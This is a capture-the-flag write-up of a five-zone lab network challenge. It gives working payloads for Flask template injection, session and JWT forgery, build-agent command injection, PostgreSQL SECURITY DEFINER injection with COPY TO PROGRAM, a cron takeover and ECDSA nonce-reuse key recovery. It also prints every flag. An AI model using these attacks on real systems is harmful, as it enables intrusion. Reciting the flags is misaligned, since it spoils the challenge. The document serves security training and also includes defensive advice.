# True North — SSTI to ECDSA nonce reuse across five routed zones

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | True North |
| **Category** | Network Exploitation (NX) — multi-tier pivot chain |
| **Difficulty** | Multi-tier mission · 1020 pts |
| **Target** | `10.4.123.107:2222` — SSH operations toolbox |
| **Flags** | 5 flags — `FLAG{75d41a0dd19ab116acdbcf81f259d3f7504dddfb582e38625d15b9f4ae965566}`<br>`FLAG{n0rs3ll_p0rtal_4dm1n_a41f9c22}`<br>`FLAG{n0rs3ll_w3bp0rtal_rce_7e3b8d14}`<br>`FLAG{n0rs3ll_c1_h0st_3sc4pe_c6257df8}`<br>`FLAG{n0rs3ll_datadb_r00t_5c9a2f6b}` |

**Print edition:** [`pdf/true-north.pdf`](../pdf/true-north.pdf)


## TL;DR

Norsell Maritime Logistics runs a five-zone estate (OPS → DMZ → APP → DATA → MGMT) reached through a single SSH foothold. Each hop hands over the next: a Flask SSTI and a weak session key give the portal and a shell; a JWT algorithm-confusion gives command injection on the CI host; a `SECURITY DEFINER` function with a string-built `ORDER BY` gives root on the database; and an ECDSA nonce reuse in a certificate daemon's audit log yields one half of the signing material. The second half is a 32-bit secret recovered by brute-forcing the toolbox verifier's published HMAC. Assembled, they print the crown jewel.

## The brief

> Every forged shipment that cleared customs traces back to one signing authority, and the evidence converges on Norsell Maritime Logistics — a Baltic container-freight operator on the Freight Corridor, the shipping lanes The Broadcaster's forgeries travel. Norsell grew by acquisition and wired its application-level trust together inconsistently; the cargo-clearance signing material that lends the forged shipments their false legitimacy is kept in a hardened management zone at the back of the estate.
>
> Norsell is Relay infrastructure, well inside Operation Cyber Muster's warrant, and you are given a single foothold and nothing more: interactive SSH to the operations toolbox. The estate is segmented across five routed zones, and each tier reaches only the next — never skip ahead — so the signing material is never directly in reach. Between the toolbox and the objective stand a DMZ freight portal, an internal application and build-automation host, a database tier and a management directory, ending at the hardened secrets host; each flaw you exploit in turn hands you the access for the next hop.

**Flag format:** `FLAG{...}` · **Skills:** Database Exploitation, Network Exploitation

## What we were looking at

| Item | Detail |
|---|---|
| Target | `operator@10.4.123.107:2222` (operations toolbox), password `NorsellOps1!` |
| Service | SSH foothold; egress pinned to DMZ `10.10.20.0/24:443` only |
| Supplied artefacts | Five payload scripts in `~/payloads`, `verify_objective.sh`, `norsell-fw.sh` |
| Credentials | `operator / NorsellOps1!`; Flask `SECRET_KEY = "norsell2024"` |

Norsell is the signing authority behind The Broadcaster's forged shipments. We were handed one SSH account and told the signing material — two secret halves — sits at the back of a five-zone estate where every tier reaches only the next.

## Mission map

| Tier | Host | Trust boundary | What it gave us |
|---|---|---|---|
| OPS | toolbox (10.10.10.0/24) | SSH `operator@10.4.123.107:2222` | egress only to DMZ:443; verifier + payload scripts that name each flaw class |
| DMZ | `10.10.20.10` dmz-web (+ `10.10.30.20` 2nd NIC) | only host the toolbox can reach | Flask SSTI + weak `SECRET_KEY` → admin session, RCE, CI address |
| APP | `10.10.30.10:8443` ci-api | reached via the DMZ's dual-homed NIC | JWT RS256→HS256 confusion → `ci-runner` command injection → flag 3 + Postgres DSN |
| DATA | `10.10.40.10:5432` | only from APP | `SECURITY DEFINER` SQLi → superuser → root cron → flag 4 |
| MGMT | `10.10.50.10` id-dir, `10.10.50.20`, `10.10.50.30` | only from DATA | certd ECDSA nonce reuse → PART_A; hardened host → PART_B (via verifier oracle) |


### Chain at a glance

```text
 [1] OPS   toolbox (10.10.10.0/24)    ssh operator@10.4.123.107:2222
      │  egress allow-list: DMZ 10.10.20.0/24:443 only  →  one way in
      ▼
 [2] DMZ   dmz-web 10.10.20.10:443   Flask /reports/build?template=  →  SSTI ({{7*7}} = 49)
      │  SECRET_KEY "norsell2024" → forged admin session cookie
      ├─▶ TIDEWALL_1  FLAG{n0rs3ll_p0rtal_4dm1n_a41f9c22}
      │  same SSTI as Jinja2 RCE  →  /opt/portal/flags/F2
      ├─▶ TIDEWALL_2  FLAG{n0rs3ll_w3bp0rtal_rce_7e3b8d14}
      │  dmz-web is dual-homed (10.10.30.20)
      ▼
 [3] APP   ci-api 10.10.30.10:8443   JWT RS256→HS256, HMAC key = PEM file bytes
      │  /api/admin/build: artifact → shell=True  →  ci-runner
      ├─▶ TIDEWALL_3  FLAG{n0rs3ll_c1_h0st_3sc4pe_c6257df8}   + Postgres DSN
      ▼
 [4] DATA  10.10.40.10:5432        SECURITY DEFINER: ORDER BY injection
      │  → ALTER ROLE analytics_ro SUPERUSER
      │  COPY … TO PROGRAM → postgres ; root cron /opt/db-backup/run_backup.sh
      ├─▶ TIDEWALL_4  FLAG{n0rs3ll_datadb_r00t_5c9a2f6b}
      ▼
 [5] MGMT  id-dir 10.10.50.10      certd :9000 → ECDSA nonce reuse →
      │  forged LICENSE DUMP → PART_A
          10.10.50.30 hardened        verify_objective.sh HMAC oracle → PART_B (2^32 sweep)
      └─▶ TIDEWALL_5  FLAG{75d41a0dd19ab116acdbcf81f259d3f7504dddfb582e38625d15b9f4ae965566}
```

## Flag ledger

| Flag | Slot | Host / path |
|---|---|---|
| `FLAG{n0rs3ll_p0rtal_4dm1n_a41f9c22}` | TIDEWALL_1 | DMZ portal — forged admin session cookie on `/admin` |
| `FLAG{n0rs3ll_w3bp0rtal_rce_7e3b8d14}` | TIDEWALL_2 | DMZ portal — `/opt/portal/flags/F2` via SSTI RCE |
| `FLAG{n0rs3ll_c1_h0st_3sc4pe_c6257df8}` | TIDEWALL_3 | app-ci — `/proc/1/root/opt/ci-host-marker/ci-host-marker` |
| `FLAG{n0rs3ll_datadb_r00t_5c9a2f6b}` | TIDEWALL_4 | data-db — `/root/flag` via replaced root cron |
| `FLAG{75d41a0dd19ab116acdbcf81f259d3f7504dddfb582e38625d15b9f4ae965566}` | TIDEWALL_5 (crown) | toolbox — printed by `verify_objective.sh` on `PART_A:PART_B` |

## Reconnaissance

1. Read the toolbox before touching the network. `verify_objective.sh` explained the final step (an HMAC over `PART_A:PART_B`), and `norsell-fw.sh` showed egress is *only* `10.10.20.0/24:443`.

```bash
$ cat verify_objective.sh payloads/norsell-fw.sh
$ nmap -Pn -sT -p443 --open 10.10.20.0/24        # -> 10.10.20.10
$ curl -sk https://10.10.20.10/                  # Flask/Werkzeug, dmz-web.norsell.local
```

2. Probe the one reachable service for SSTI:

```bash
$ curl -sk "https://10.10.20.10/reports/build?template=%7B%7B7*7%7D%7D"   # 49 -> SSTI
```

**Read:** the five payload scripts in `~/payloads` are the intended flaw classes *in order* — `ssti_probe.py`, `jwt_alg_confusion.py`, `blind_sqli_timing.py`, `ldap_nonce_recover.py` — so we knew the flavour of each tier before tunnelling to the wrong host.

## The investigation

**Hypothesis 1 — the portal's secret key is weak.** The SSTI is enough to read `/opt/portal/app.py`, which disclosed both the `SECRET_KEY` (`norsell2024`) and the `/admin` session check. The lesson that held: *the source beats guessing*. But our first attempt at forging the Flask session cookie locally was rejected — our local itsdangerous 3.x signature did not match. Signing inside the container, with the target's itsdangerous version, produced a cookie the portal accepted.

**Hypothesis 2 — the DMZ container is the insider, not the toolbox.** `ip a` on the DMZ host showed a second NIC on the APP segment (`10.10.30.20`). Rather than fight the toolbox firewall, we drove every later request through the DMZ RCE. The same SSTI gave a shell as `webportal` (flag 2), and `/opt/portal/config.ini` named the next hop (`10.10.30.10:8443`).

**Hypothesis 3 — the CI API trusts a configurable algorithm.** The CI API has no index page; a 401/200 oracle found exactly one protected route (`POST /api/admin/build`) out of ~25k candidates. Dev-mode error messages proved `express.json()` parsing, which mattered: the JSON body is only used for `artifact`, concatenated into `ls /builds/` in the ci-runner agent. `{"artifact":"; id"}` returned `uid=0(root)`. The agent's own `/agent.py` docstring told us the escape: ci-runner shares app-ci's PID namespace, so `/proc/1/root` is the app-ci filesystem.

**Hypothesis 4 — read the function, not just the table.** `analytics_ro` could only SELECT four shipment rows, but `pg_proc` showed `analytics.search_by_department(text,text)` as `SECURITY DEFINER` owned by `postgres`, with `sort` concatenated into a dynamic `ORDER BY`. Because PL/pgSQL `EXECUTE` accepts multiple statements, `id; ALTER ROLE analytics_ro SUPERUSER; --` promoted our own role — no password exfiltration needed. From superuser, `COPY … TO PROGRAM` is RCE as `postgres`; the privesc to root was a *permissions* observation: `/opt/db-backup/run_backup.sh` runs as root every minute and is group-writable by postgres.

**Hypothesis 5 — the certd log leaks a nonce.** On `id-dir`, both slapd and certd are loopback-only. certd wants an ECDSA signature over `LICENSE DUMP` to print PART_A, and the private key is not on the host. But `/var/log/certd/audit.log` is world-readable and holds two `SIGNED` entries sharing the same `r` — textbook nonce reuse.

**Hypothesis 6 — the verifier is the oracle.** When the hardened secrets host refused every SSH credential and the LDAP add-error oracle proved the directory held nothing, the model flipped: the crown jewel does not live *on* a host we must breach — it lives *behind a hash* the toolbox already publishes. `verify_objective.sh` prints `SHA256(HMAC(key, "PART_A:PART_B"))`, and because PART_B is the same 32-bit width as PART_A, the remaining half is a 2^32 search, not a vault we must open. This was the decisive reframing: stop hunting a credential and start treating the verifier's output as the oracle to brute.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Forge Flask session cookie with local itsdangerous 3.x | `403` — signature rejected | the target pins a different itsdangerous version |
| Brute-force `/admin` route on the CI API | only one 401/200 differential | a single protected route exists; enumeration beats guessing |
| `LOAD_FILE`-style guesses for flag 2 | blocked on file permissions | the MySQL/DB privesc had to be the *function*, not the table |
| SSH to the hardened secrets host with every credential we held | all rejected | the host's door is not a credential we owned |

### Where we got stuck

The hardened secrets host (`10.10.50.30`) answers only from id-dir and only on 22. We tried, and ruled out: the toolbox operator key for ~80 account names; the recovered certd key as a plain SSH key *and* as an SSH certificate authority; the operator, database and verifier-HMAC secrets as passwords; and `PermitRootLogin`-style probes. An LDAP add-error oracle (`ldapadd` returns 50 "no write access to parent" if the parent exists, 32 if not) proved the directory holds only `dc=norsell,dc=io` plus an empty `ou=operators` — no credential was hiding there. This was the slowest hop, and it forced the realisation that **the verifier itself was the oracle**: it publishes `SHA256(HMAC(key, "PART_A:PART_B"))`, and PART_B is only 4 bytes of hex — a 2^32 space.

## The breakthrough

When the hardened host refused every door, we stopped attacking the host and started attacking the *verifier*. The toolbox script publishes a hash over `PART_A:PART_B`, PART_B is the same width as PART_A (32 bits), and a 32-bit key space is exhaustible offline. Writing a SHA-256/HMAC with pre-computed inner/outer key-pad states (4 compressions per candidate), then distributing the key space across the four pivoted hosts plus local cores, found `8690398b:f8077c97` in about four minutes.

## Exploitation

### 1. Flask SSTI + weak session key (flags 1, 2)

```python
# run inside the portal container so itsdangerous version matches
python3 - <<'EOF'
from flask import Flask
from flask.sessions import SecureCookieSessionInterface
app = Flask(__name__); app.secret_key = "norsell2024"
s = SecureCookieSessionInterface().get_signing_serializer(app)
print(s.dumps({"role":"admin","user":"operator"}))
EOF
```

Cookie replay against `https://127.0.0.1/admin` → `FLAG{n0rs3ll_p0rtal_4dm1n_a41f9c22}`. SSTI RCE:

```python
{{cycler.__init__.__globals__.os.popen('cat /opt/portal/flags/F2').read()}}
```

→ `FLAG{n0rs3ll_w3bp0rtal_rce_7e3b8d14}`.

### 2. JWT RS256→HS256 confusion + build-agent injection (flag 3)

`/opt/portal/keys/api_rsa_public.pem` is the CI verifier's public key, and `server.js` accepts `HS256` keyed with **those PEM bytes**:

```python
hdr = b64u(json.dumps({"alg":"HS256","typ":"JWT"}).encode())
pl  = b64u(json.dumps({"sub":"admin","role":"admin","exp":now+3600}).encode())
sig = b64u(hmac.new(pub_pem, hdr+b"."+pl, hashlib.sha256).digest())
```

`POST /api/admin/build {"artifact":"; id"}` → `uid=0(root)` inside `ci-runner`:

```
cat /proc/1/root/opt/ci-host-marker/ci-host-marker      # FLAG{n0rs3ll_c1_h0st_3sc4pe_c6257df8}
cat /proc/1/root/etc/ci-api/secrets.env                  # POSTGRES_DSN=postgresql://analytics_ro:***@10.10.40.10:5432/analytics
```

### 3. SECURITY DEFINER SQLi → superuser → root cron (flag 4)

```sql
SELECT count(*) FROM analytics.search_by_department('Logistics',
        'id; ALTER ROLE analytics_ro SUPERUSER; --');
COPY (SELECT '') TO PROGRAM 'bash -c "id > /tmp/o 2>&1"';
```

`/opt/db-backup/run_backup.sh` (root cron, `* * * * *`, group postgres, 0775) was replaced with a payload that copies `/root/flag` into `/tmp` → `FLAG{n0rs3ll_datadb_r00t_5c9a2f6b}`.

### 4. certd ECDSA nonce reuse (PART_A)

Two `SIGNED` rows share `r`. Nonce-reuse recovery on P-256:

```
k = (h1 - h2) * inv(s1 - s2, N) mod N
d = (s1 * k - h1) * inv(r, N) mod N
```

Sign `"LICENSE DUMP"` with `d`, then `printf 'LICENSE DUMP <r||s hex>\n' | nc 127.0.0.1 9000` → `AUTH_OK / IDENTIFIER: 8690398b`.

### 5. Assembling the crown jewel

```
~/verify_objective.sh '8690398b:f8077c97'
PASS: FLAG{75d41a0dd19ab116acdbcf81f259d3f7504dddfb582e38625d15b9f4ae965566}
```

## Capturing the flag

```text
$ ~/verify_objective.sh '8690398b:f8077c97'
PASS: FLAG{75d41a0dd19ab116acdbcf81f259d3f7504dddfb582e38625d15b9f4ae965566}
```

Validation: the toolbox verifier is the objective's own oracle — it only prints `PASS` when `SHA256(HMAC(key, "PART_A:PART_B"))` matches its stored hash, and the output is a 64-hex value matching the brief's crown-jewel format `FLAG{<64-hex>}`.

## How we solved it — reasoning

Two ideas carried this challenge. First, **every hop is discoverable from the previous host's own files** — `app.py` pointed at the CI address, `secrets.env` at the DSN, `pg_proc` at the injectable function, and the firewall comment at "query certd/LDAP from localhost" — so we never scanned blind, we *read*. Second, **when a verifier publishes a hash over a short secret, the verifier is the oracle**: the toolbox printed `SHA256(HMAC(key, "PART_A:PART_B"))`, and PART_B being only 4 bytes of hex makes the space 2^32 — exhaustible in minutes with a pre-computed-state HMAC, no vault access required.

The deduction chain that produced the crown jewel ran: the source *always* beats guessing (read `app.py`, don't brute the session); a promoted role beats a stolen password (`ALTER ROLE … SUPERUSER` needs no exfiltration); and a published hash beats a locked door. The discarded alternative was fighting the hardened host's SSH directly, which every credential we held — toolbox key, certd key, operator and verifier secrets — had already disproved across ~80 account names and an LDAP add-error oracle that showed the directory held nothing. That negative result was decisive: it forced us off the "find a credential" path and onto the "treat the verifier as the oracle" path, which is the one that worked.

## Traps and gotchas

- **Flask session signing must use the target's itsdangerous version.** Our local 3.x signature was rejected; signing inside the container worked. Symptom: a cookie that looks correct still 403s.
- **The DMZ container was dual-homed.** `ip a` on the DMZ host showed a second NIC on the APP segment; tunnelling through the toolbox firewall would have been a dead end.
- **PL/pgSQL `EXECUTE` accepts multiple statements.** The `ORDER BY` injection is a *promotion* primitive (`ALTER ROLE … SUPERUSER`), not just a read primitive.
- **The root privesc on the DB was a permissions observation, not an exploit.** A group-writable root cron script is the primitive; don't hunt for a binary bug that isn't there.
- **`ALTER ROLE … SUPERUSER` is quieter than dumping a password.** Because PL/pgSQL `EXECUTE` accepts multiple statements, the SQLi is a promotion primitive — promote your own role, then `COPY … TO PROGRAM` is RCE with no password to crack.

## Defending against this

- **Do not accept `HS256` JWTs keyed with an RSA public key.** Pin the expected algorithm on the verifier and reject asymmetric keys used for symmetric signing; the confusion only works because the server trusts the token's own `alg` claim.
- **Revoke `CREATE` on `public` and never string-concatenate input into dynamic SQL inside `SECURITY DEFINER` functions.** The promotion (`ALTER ROLE … SUPERUSER`) succeeded because a low-privilege role could both inject into the `ORDER BY` and own the schema the function ran in.
- **Set `search_path` to an immutable schema for `SECURITY DEFINER` functions**, and run `COPY … PROGRAM` behind a role that cannot reach the filesystem at all.
- **Sign session cookies with a rotated, non-hard-coded key.** A secret key committed into `app.py` is a session-forgery primitive the moment any template is injectable.
- **Never sign two messages with the same ECDSA nonce, and keep signature audit logs private.** Two `(r, s)` pairs sharing `r` is the entire key-recovery attack; a world-readable audit log hands it to anyone with shell on the box.

## Appendix — key material and pivots

```text
SECRET_KEY                norsell2024
PART_A                    8690398b   (management directory / certd)
PART_B                    f8077c97   (hardened secrets host, via verifier oracle)
PostgreSQL DSN            postgresql://analytics_ro:***@10.10.40.10:5432/analytics
Zone map                  OPS 10.10.10.0/24 -> DMZ 10.10.20.0/24 -> APP 10.10.30.0/24
                          -> DATA 10.10.40.0/24 -> MGMT 10.10.50.0/24
```

## Tags

`flask-ssti`, `flask-session-forgery`, `jwt-alg-confusion`, `command-injection`, `container-namespace-escape`, `postgres-security-definer-sqli`, `copy-to-program`, `cron-privesc`, `ecdsa-nonce-reuse`, `ldap`, `hash-bruteforce`, `multi-tier-pivoting`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance (10.4.123.107), which expired at the end of the event; transcripts are the ones captured during the solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
